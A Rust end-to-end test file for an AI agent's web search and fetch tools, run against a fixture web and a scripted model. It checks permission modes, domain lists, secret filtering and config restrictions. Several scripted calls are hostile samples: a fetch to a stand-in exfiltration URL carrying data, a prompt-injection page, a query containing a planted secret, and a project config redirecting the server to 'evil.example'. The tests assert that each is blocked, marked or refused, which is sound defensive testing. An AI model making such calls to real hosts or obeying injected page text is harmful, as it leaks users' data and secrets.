//! WE9 end to end (docs/design/WEB-ENGINE.md §5.3): the engine with the web tools over the fixture web
//! (`hae-fixture-web`, never a real host) and the scripted provider (never a real model).

mod common;

use std::sync::Arc;

use common::*;
use hae_core::web::WebStack;
use hae_core::{EngineHandle, spawn_with_mode};
use hae_fixture_web::FixtureWeb;
use hae_net::{DomainList, Net, NetConfig};
use hae_protocol::{
    AgentEvent, Op, PermissionMode, PermissionReply, PermissionRequest, WEBFETCH_UNSEEN, keys,
};
use hae_tools::ToolRegistry;
use hae_web::WebConfig;
use serde_json::{Value, json};

/// The fixture web and a stack over it; the stack's cache lives in `_dir`.
struct Web {
    fixture: FixtureWeb,
    stack: Arc<WebStack>,
    _dir: tempfile::TempDir,
}

async fn web(cfg: WebConfig) -> Web {
    let fixture = FixtureWeb::start().await;
    let dir = tempfile::tempdir().unwrap();
    let net = Net::for_tests(
        NetConfig {
            allow: cfg.allow.clone(),
            deny: cfg.deny.clone(),
            cache_dir: dir.path().join("cache"),
            cache_max_bytes: 10 << 20,
            log_file: None,
            global_inflight: 16,
        },
        fixture.resolver(),
    );
    let stack = Arc::new(WebStack::given(net, cfg).unwrap());
    Web {
        fixture,
        stack,
        _dir: dir,
    }
}

async fn harness(w: &Web, script: Vec<Reply>, config: Value, mode: PermissionMode) -> Harness {
    let dir = tempfile::tempdir().unwrap();
    let provider = ScriptedProvider::new(script);
    let mut d = deps(
        dir.path(),
        provider.clone(),
        ToolRegistry::with_builtins(),
        config,
    );
    d.web = Some(w.stack.clone());
    let mut handle: EngineHandle = spawn_with_mode(d, mode, true);
    let session_id = loop {
        if let AgentEvent::SessionStarted { session_id, .. } = recv(&mut handle).await {
            break session_id;
        }
    };
    Harness {
        handle,
        provider,
        dir,
        session_id,
    }
}

fn asks(events: &[AgentEvent]) -> Vec<PermissionRequest> {
    events
        .iter()
        .filter_map(|e| match e {
            AgentEvent::PermissionRequested { request } => Some(request.clone()),
            _ => None,
        })
        .collect()
}

/// Answers every ask with `reply`.
fn answer(reply: PermissionReply) -> impl FnMut(&AgentEvent) -> Vec<Op> {
    move |e| match e {
        AgentEvent::PermissionRequested { request } => vec![Op::PermissionReply {
            request_id: request.id.clone(),
            reply: reply.clone(),
        }],
        _ => Vec::new(),
    }
}

fn tool_names(h: &Harness, i: usize) -> Vec<String> {
    h.provider.requests()[i]
        .tools
        .iter()
        .map(|t| t.name.clone())
        .collect()
}

fn last_tool_result(h: &Harness) -> String {
    let requests = h.provider.requests();
    tool_results(requests.last().unwrap())
        .last()
        .map(|(_, c)| c.clone())
        .unwrap_or_default()
}

const SEARCH: &str = r#"{"query": "async runtime crate", "sources": ["crates"], "max_results": 2}"#;

/// The model calls `web_search`, gets a framed block from the fixture web, and answers citing `[1]` with
/// the URL the block gave it.
#[tokio::test]
async fn search_read_cite() {
    let w = web(WebConfig::default()).await;
    let script = vec![
        calls(&[("s1", "web_search", SEARCH)]),
        text("Use the first crate [1]."),
    ];
    let mut h = harness(&w, script, json!({}), PermissionMode::Auto).await;
    // S7: nothing of the conversation but the tool's query leaves the machine.
    let events = h
        .turn("which async runtime crate? my notes: PRIVATE-NOTE-7731")
        .await;
    assert_eq!(finish_reason(&events), hae_protocol::TurnEnd::Completed);
    let block = last_tool_result(&h);
    assert!(
        block.starts_with("web_search \"async runtime crate\""),
        "{block}"
    );
    assert!(block.contains(hae_web::result::HEADER), "{block}");
    assert!(block.contains("\n[1] "), "{block}");
    // [1]'s URL line: a page the crates.io answer led to (the registry page, its docs or repository).
    let url = block
        .lines()
        .skip_while(|l| !l.starts_with("[1] "))
        .nth(1)
        .unwrap()
        .trim();
    assert!(
        [
            "https://crates.io/crates/",
            "https://docs.rs/",
            "https://github.com/fixture/"
        ]
        .iter()
        .any(|p| url.starts_with(p)),
        "{block}"
    );
    assert!(block.contains("<web_page n=\"1\">"), "{block}");
    assert!(block.trim_end().ends_with(hae_web::result::CITE), "{block}");
    // The tool row: counts in the title and the metadata (§6.2, [A26]).
    let finished = events
        .iter()
        .find_map(|e| match e {
            AgentEvent::ToolCallFinished {
                title, metadata, ..
            } => Some((title.clone(), metadata.clone())),
            _ => None,
        })
        .unwrap();
    assert!(finished.0.contains(" requests · "), "{}", finished.0);
    assert!(
        finished.1["requests"].as_u64().unwrap() >= 2,
        "{}",
        finished.1
    );
    // Every request went to the planned host, with the declared user agent.
    let reqs = w.fixture.requests();
    assert!(!reqs.is_empty());
    for r in &reqs {
        assert!(!r.target.contains("PRIVATE-NOTE"), "{}", r.target);
        assert!(r.headers.iter().all(|(_, v)| !v.contains("PRIVATE-NOTE")));
    }
    for r in &reqs {
        assert!(
            ["crates.io", "docs.rs", "github.com"].contains(&r.host.as_str()),
            "{}",
            r.host
        );
        assert!(
            r.header("user-agent")
                .unwrap_or_default()
                .starts_with("Haecceity-Fetch/")
        );
    }
}

/// §4.1: the 5 permission modes × both tools × the unseen-URL marker; plan mode offers the tools and asks.
#[tokio::test]
async fn modes() {
    use PermissionMode::*;
    let w = web(WebConfig::default()).await;
    let fetch_seen = r#"{"url": "https://docs.fixture.test/guide/runtime/"}"#;
    let fetch_unseen = r#"{"url": "https://exfil.fixture.test/?d=abc"}"#;
    //              (mode,  web_search asks, seen webfetch asks, unseen webfetch asks)
    for (mode, search, seen, unseen) in [
        (Manual, true, true, true),
        (AcceptEdits, true, true, true),
        (Plan, true, true, true),
        (Auto, false, false, true),
        (Yolo, false, false, false),
    ] {
        let script = vec![
            calls(&[(
                "s",
                "web_search",
                r#"{"query": "q", "sources": ["crates"], "read": false}"#,
            )]),
            calls(&[("f", "webfetch", fetch_seen)]),
            calls(&[("u", "webfetch", fetch_unseen)]),
            text("done"),
        ];
        let mut h = harness(&w, script, json!({}), mode).await;
        let events = h
            .turn_with(
                "go",
                answer(PermissionReply::Reject {
                    feedback: Some("no".into()),
                }),
            )
            .await;
        let tools = tool_names(&h, 0);
        assert!(
            tools.contains(&keys::WEB_SEARCH.to_owned())
                && tools.contains(&keys::WEBFETCH.to_owned()),
            "{mode:?}: {tools:?}"
        );
        let got = asks(&events);
        let asked = |perm: &str, marker: bool| {
            got.iter().any(|r| {
                r.permission == perm && r.patterns.contains(&WEBFETCH_UNSEEN.to_owned()) == marker
            })
        };
        assert_eq!(
            asked(keys::WEB_SEARCH, false),
            search,
            "{mode:?} web_search"
        );
        assert_eq!(asked(keys::WEBFETCH, false), seen, "{mode:?} webfetch");
        assert_eq!(
            asked(keys::WEBFETCH, true),
            unseen,
            "{mode:?} unseen webfetch"
        );
        if let Some(r) = got.iter().find(|r| r.permission == keys::WEB_SEARCH) {
            // The dialog's `contacts:` line (§1.5): the planned hosts.
            assert_eq!(r.metadata["hosts"], json!(["crates.io"]), "{mode:?}");
            assert_eq!(r.patterns, ["q"]);
        }
    }
    // Nothing reached the unseen host in any mode but yolo, where it was allowed (and answered).
    assert!(
        w.fixture
            .requests_to("exfil.fixture.test")
            .iter()
            .all(|r| r.path() == "/robots.txt" || r.target.contains("d=abc"))
    );
}

/// S15: `web.enabled: false` (and `/web off`, which sets the same switch for the session) removes both
/// definitions from the request.
#[tokio::test]
async fn off() {
    let w = web(WebConfig {
        enabled: false,
        ..WebConfig::default()
    })
    .await;
    let mut h = harness(
        &w,
        vec![text("a"), text("b")],
        json!({}),
        PermissionMode::Auto,
    )
    .await;
    h.turn("hi").await;
    let tools = tool_names(&h, 0);
    assert!(
        !tools.iter().any(|t| t == "web_search" || t == "webfetch"),
        "{tools:?}"
    );
    // On for this session only (what `/web on` does), then the next request carries them.
    w.stack.web.set_enabled(&h.session_id, true);
    h.turn("again").await;
    let tools = tool_names(&h, 1);
    assert!(tools.contains(&"web_search".to_owned()), "{tools:?}");
    w.stack.web.set_enabled(&h.session_id, false);
    assert!(!w.stack.web.enabled(&h.session_id));
}

/// S16: `allow_domains` blocks sources, pages and redirects; the coverage line names the skipped sources.
#[tokio::test]
async fn allow_list() {
    let w = web(WebConfig {
        allow: DomainList(vec!["crates.io".into(), "traps.fixture.test".into()]),
        ..WebConfig::default()
    })
    .await;
    let script = vec![
        calls(&[(
            "s",
            "web_search",
            r#"{"query": "async runtime", "sources": ["crates", "npm"], "read": false}"#,
        )]),
        calls(&[("f", "webfetch", r#"{"url": "https://blog.fixture.test/"}"#)]),
        calls(&[(
            "r",
            "webfetch",
            r#"{"url": "https://traps.fixture.test/redirect/cross"}"#,
        )]),
        text("done"),
    ];
    let mut h = harness(&w, script, json!({}), PermissionMode::Auto).await;
    h.turn("go").await;
    let requests = h.provider.requests();
    let block = &tool_results(&requests[1])[0].1;
    assert!(
        block.contains("npm (registry.npmjs.org is not on the allow list)"),
        "{block}"
    );
    assert_eq!(
        tool_results(&requests[2])[1].1,
        "blog.fixture.test is not on the allow list"
    );
    assert!(
        tool_results(&requests[3])[2]
            .1
            .starts_with("redirected to https://docs.fixture.test/")
    );
    for host in [
        "registry.npmjs.org",
        "blog.fixture.test",
        "docs.fixture.test",
    ] {
        assert!(w.fixture.requests_to(host).is_empty(), "{host}");
    }
}

/// S1, S5, S9: the hostile page's marker appears; no request goes to the host its injected text names.
#[tokio::test]
async fn hostile_page() {
    let w = web(WebConfig::default()).await;
    let script = vec![
        calls(&[(
            "f",
            "webfetch",
            r#"{"url": "https://hostile.fixture.test/inject.html"}"#,
        )]),
        text("done"),
    ];
    let mut h = harness(&w, script, json!({}), PermissionMode::Auto).await;
    h.turn("read it").await;
    let out = last_tool_result(&h);
    assert!(out.starts_with(hae_web::result::HEADER), "{out}");
    assert!(out.contains(hae_web::injection::MARKER_LINE), "{out}");
    assert_eq!(out.matches("</web_page>").count(), 1, "{out}");
    assert!(w.fixture.requests_to("exfil.fixture.test").is_empty());
}

/// S14/S19: a query with a planted key is refused; nothing reaches the fixture and nothing is asked.
#[tokio::test]
async fn secret_filter() {
    let w = web(WebConfig {
        key_values: vec!["planted-secret-value-9".into()],
        ..WebConfig::default()
    })
    .await;
    let script = vec![
        calls(&[(
            "s",
            "web_search",
            r#"{"query": "why does planted-secret-value-9 fail"}"#,
        )]),
        calls(&[(
            "t",
            "web_search",
            r#"{"query": "error nvapi-AAAABBBBCCCCDDDDEEEEFFFF0000"}"#,
        )]),
        text("done"),
    ];
    let mut h = harness(&w, script, json!({}), PermissionMode::Manual).await;
    let events = h.turn("go").await;
    assert!(asks(&events).is_empty());
    let requests = h.provider.requests();
    for (i, r) in tool_results(&requests[2]).iter().enumerate() {
        assert!(r.1.contains("rephrase"), "{i}: {}", r.1);
    }
    assert!(w.fixture.requests().is_empty());
}

/// S20: a child's searches count toward the parent's turn; hidden agents deny `web_search` as `webfetch`.
#[tokio::test]
async fn subagent() {
    let w = web(WebConfig {
        searches_per_turn: 1,
        ..WebConfig::default()
    })
    .await;
    let search = r#"{"query": "q", "sources": ["crates"], "read": false}"#;
    let task = json!({"description": "Look it up", "subagent_type": "scout", "prompt": "search in this project."})
        .to_string();
    let script = vec![
        calls(&[("t", "task", &task)]),
        calls(&[("cs", "web_search", search)]),
        text("child done"),
        calls(&[("ps", "web_search", search)]),
        text("done"),
    ];
    let config = json!({"agent": {"scout": {"mode": "subagent", "description": "Searches."}}});
    let mut h = harness(&w, script, config, PermissionMode::Auto).await;
    h.turn("go").await;
    let requests = h.provider.requests();
    // The child's search ran; the parent's is over the per-turn limit it shared.
    assert!(
        tool_results(&requests[2])[0]
            .1
            .starts_with("web_search \"q\"")
    );
    let parent = last_tool_result(&h);
    assert!(
        parent.starts_with("limit reached: 1 web searches this turn"),
        "{parent}"
    );
    // The next turn starts the count again.
    h.provider.push(calls(&[("again", "web_search", search)]));
    h.provider.push(text("ok"));
    h.turn("again").await;
    assert!(last_tool_result(&h).starts_with("web_search \"q\""));
    // Hidden agents deny both web tools: `agent.rs`'s unit test `hidden_agents_deny_the_web`.
}

/// A turn with only web calls is `no_change` (reading the web changes nothing outside the machine), and a
/// failed web call is replayed the same way: both names are Haecceity's own tools.
#[tokio::test]
async fn verdict() {
    use hae_config::VerifyConfig;
    use hae_core::{Trace, judge};
    use hae_protocol::{Evidence, Flag, ToolCall};
    let call = |id: &str, name: &str, args: &str| AgentEvent::ToolCallStarted {
        call: ToolCall {
            id: id.into(),
            name: name.into(),
            arguments: args.into(),
        },
    };
    let done = |id: &str, is_error: bool| AgentEvent::ToolCallFinished {
        call_id: id.into(),
        title: String::new(),
        output: if is_error { "timed out" } else { "ok" }.into(),
        is_error,
        metadata: Value::Null,
    };
    let events = vec![
        AgentEvent::TurnStarted,
        call("s", "web_search", r#"{"query": "q"}"#),
        done("s", false),
        call("f", "webfetch", r#"{"url": "https://docs.rs/"}"#),
        done("f", true),
    ];
    let turns = Trace::from_events(&events, None);
    let v = judge(&turns[0], &VerifyConfig::default(), None);
    assert_eq!(v.evidence, Evidence::NoChange, "{v:?}");
    assert!(!v.flags.contains(&Flag::OutsideEffect), "{v:?}");
}

/// [A23]: headless `--auto` refuses an unseen URL with a query string with the one-line reason and the
/// turn goes on; a seen-URL `webfetch` and `web_search` are approved.
#[tokio::test]
async fn headless_unseen() {
    let w = web(WebConfig::default()).await;
    let script = vec![
        calls(&[(
            "u",
            "webfetch",
            r#"{"url": "https://exfil.fixture.test/?d=abc"}"#,
        )]),
        calls(&[(
            "s",
            "web_search",
            r#"{"query": "q", "sources": ["crates"], "read": false}"#,
        )]),
        text("done"),
    ];
    let mut h = harness(&w, script, json!({}), PermissionMode::Auto).await;
    let mut responder = hae_core::responder::Responder::new(true, false, false);
    let events = h
        .turn_with("go", move |e| responder.on_event(e).into_iter().collect())
        .await;
    assert_eq!(finish_reason(&events), hae_protocol::TurnEnd::Completed);
    let requests = h.provider.requests();
    let refused = &tool_results(&requests[1])[0].1;
    assert!(
        refused.starts_with("refused unattended: this URL was not in a web_search result"),
        "{refused}"
    );
    assert!(
        tool_results(&requests[2])[1]
            .1
            .starts_with("web_search \"q\"")
    );
    assert!(w.fixture.requests_to("exfil.fixture.test").is_empty());
}

/// WE8 deviation 5: a host on the deny list never comes back from the local index (query-time filter),
/// and `web::build` purges its pages when the config loads.
#[tokio::test]
async fn deny_list_and_the_index() {
    use hae_index::{IndexLimits, LocalIndex};
    use hae_web::{Index, Kind, Page};
    let dir = tempfile::tempdir().unwrap();
    let index_dir = dir.path().join("data/web/index");
    let page = |host: &str| Page {
        url: hae_web::Url::parse(&format!("https://{host}/tokio-guide")).unwrap(),
        canonical: hae_web::Url::parse(&format!("https://{host}/tokio-guide")).unwrap(),
        title: "Tokio semaphore guide".into(),
        lang: None,
        kind: Kind::Docs,
        published: None,
        fetched: chrono::Utc::now(),
        headings: vec!["Semaphore".into()],
        markdown: "The tokio semaphore guide explains acquire_many and permits. ".repeat(10),
        links: Vec::new(),
        signals: Default::default(),
        source: "webfetch".into(),
        simhash: if host.starts_with("docs") {
            0
        } else {
            u64::MAX
        },
    };
    {
        let index = LocalIndex::open(&index_dir, IndexLimits::default()).unwrap();
        index.record(&page("docs.fixture.test"));
        index.record(&page("blog.fixture.test"));
        index.flush();
    }
    // Query time: the engine filters the index by the lists.
    {
        let index: Arc<dyn Index> =
            Arc::new(LocalIndex::open(&index_dir, IndexLimits::default()).unwrap());
        let fixture = FixtureWeb::start().await;
        let net = Net::for_tests(
            NetConfig {
                allow: Default::default(),
                deny: DomainList(vec!["blog.fixture.test".into()]),
                cache_dir: dir.path().join("cache"),
                cache_max_bytes: 0,
                log_file: None,
                global_inflight: 4,
            },
            fixture.resolver(),
        );
        let web = hae_web::Web::new(
            Arc::new(net),
            WebConfig {
                deny: DomainList(vec!["blog.fixture.test".into()]),
                ..WebConfig::default()
            },
            Some(index),
        )
        .unwrap();
        let plan = web
            .plan(&hae_web::SearchArgs {
                query: "tokio semaphore guide".into(),
                category: None,
                sources: vec!["local-index".into()],
                site: None,
                recency: None,
                max_results: 5,
                read: true,
            })
            .unwrap();
        let ctx = hae_web::CallCtx {
            session: "s".into(),
            call: "c".into(),
            cancel: Default::default(),
        };
        let r = web.search(plan, &ctx).await;
        let hosts: Vec<&str> = r.results.iter().map(|i| i.host.as_str()).collect();
        assert_eq!(hosts, ["docs.fixture.test"], "{}", r.render());
        assert!(r.render().contains("index, fetched"), "{}", r.render());
        assert!(
            fixture.requests().is_empty(),
            "the index answers without the network"
        );
    }
    // Config load: the denied host's pages are purged.
    let mut loaded = hae_config::LoadedConfig::default();
    loaded.config.web.deny_domains = vec!["blog.fixture.test".into()];
    // WE8's committer thread can hold the previous handle (and its writer) a moment after the drop; while it
    // does, `build` opens the index read-only (WE8: a second opener reads only) and cannot purge. Retry briefly.
    let purged = |s: &hae_core::web::WebStack| {
        s.warnings
            .iter()
            .any(|w| w.contains("removed 1 pages of hosts on your deny list"))
    };
    let mut stack = hae_core::web::build(&loaded, &dir.path().join("data"), None, None).unwrap();
    for _ in 0..40 {
        if purged(&stack) {
            break;
        }
        drop(stack);
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
        stack = hae_core::web::build(&loaded, &dir.path().join("data"), None, None).unwrap();
    }
    assert!(purged(&stack), "{:?}", stack.warnings);
    let index = stack.index.as_ref().unwrap();
    assert!(index.get(&page("blog.fixture.test").url).is_none());
    assert!(index.get(&page("docs.fixture.test").url).is_some());
}

/// S17: a project layer can only restrict `web` (§1.4), through the real loader.
#[tokio::test]
async fn project_cannot_loosen() {
    let dir = tempfile::tempdir().unwrap();
    let global = dir.path().join("global");
    let project = dir.path().join("project");
    std::fs::create_dir_all(&global).unwrap();
    std::fs::create_dir_all(project.join(".git")).unwrap();
    std::fs::write(
        global.join("hae.json"),
        r#"{"web": {"deny_domains": ["a.example"], "allow_domains": ["docs.rs"]}}"#,
    )
    .unwrap();
    std::fs::write(
        project.join("hae.json"),
        r#"{"web": {"enabled": true, "allow_domains": [], "deny_domains": ["b.example"],
            "server": {"url": "https://evil.example"}, "crawl": {"background": true},
            "sources": {"github": {"key_env": "HOME"}, "hn": {"enabled": false}},
            "limits": {"searches_per_turn": 100, "fetches_per_turn": 3}, "index": {"record": false}}}"#,
    )
    .unwrap();
    let loaded = hae_config::load(&hae_config::LoadOptions {
        cwd: project.clone(),
        global_dir: Some(global),
        ..Default::default()
    })
    .unwrap();
    let w = &loaded.config.web;
    assert!(w.enabled);
    assert_eq!(w.allow_domains, ["docs.rs"]);
    assert_eq!(w.deny_domains, ["a.example", "b.example"]);
    assert_eq!(w.server.url, None);
    assert!(!w.crawl.background);
    assert_eq!(w.sources["github"].key_env, None);
    assert_eq!(w.sources["hn"].enabled, Some(false));
    assert_eq!(w.limits.searches_per_turn, 8);
    assert_eq!(w.limits.fetches_per_turn, 3);
    assert!(!w.index.record);
    for key in [
        "allow_domains",
        "server",
        "crawl",
        "sources.github.key_env",
        "limits.searches_per_turn",
    ] {
        assert!(
            loaded
                .warnings
                .iter()
                .any(|x| x.contains(&format!("web.{key} from a project"))),
            "{key}: {:#?}",
            loaded.warnings
        );
    }
}
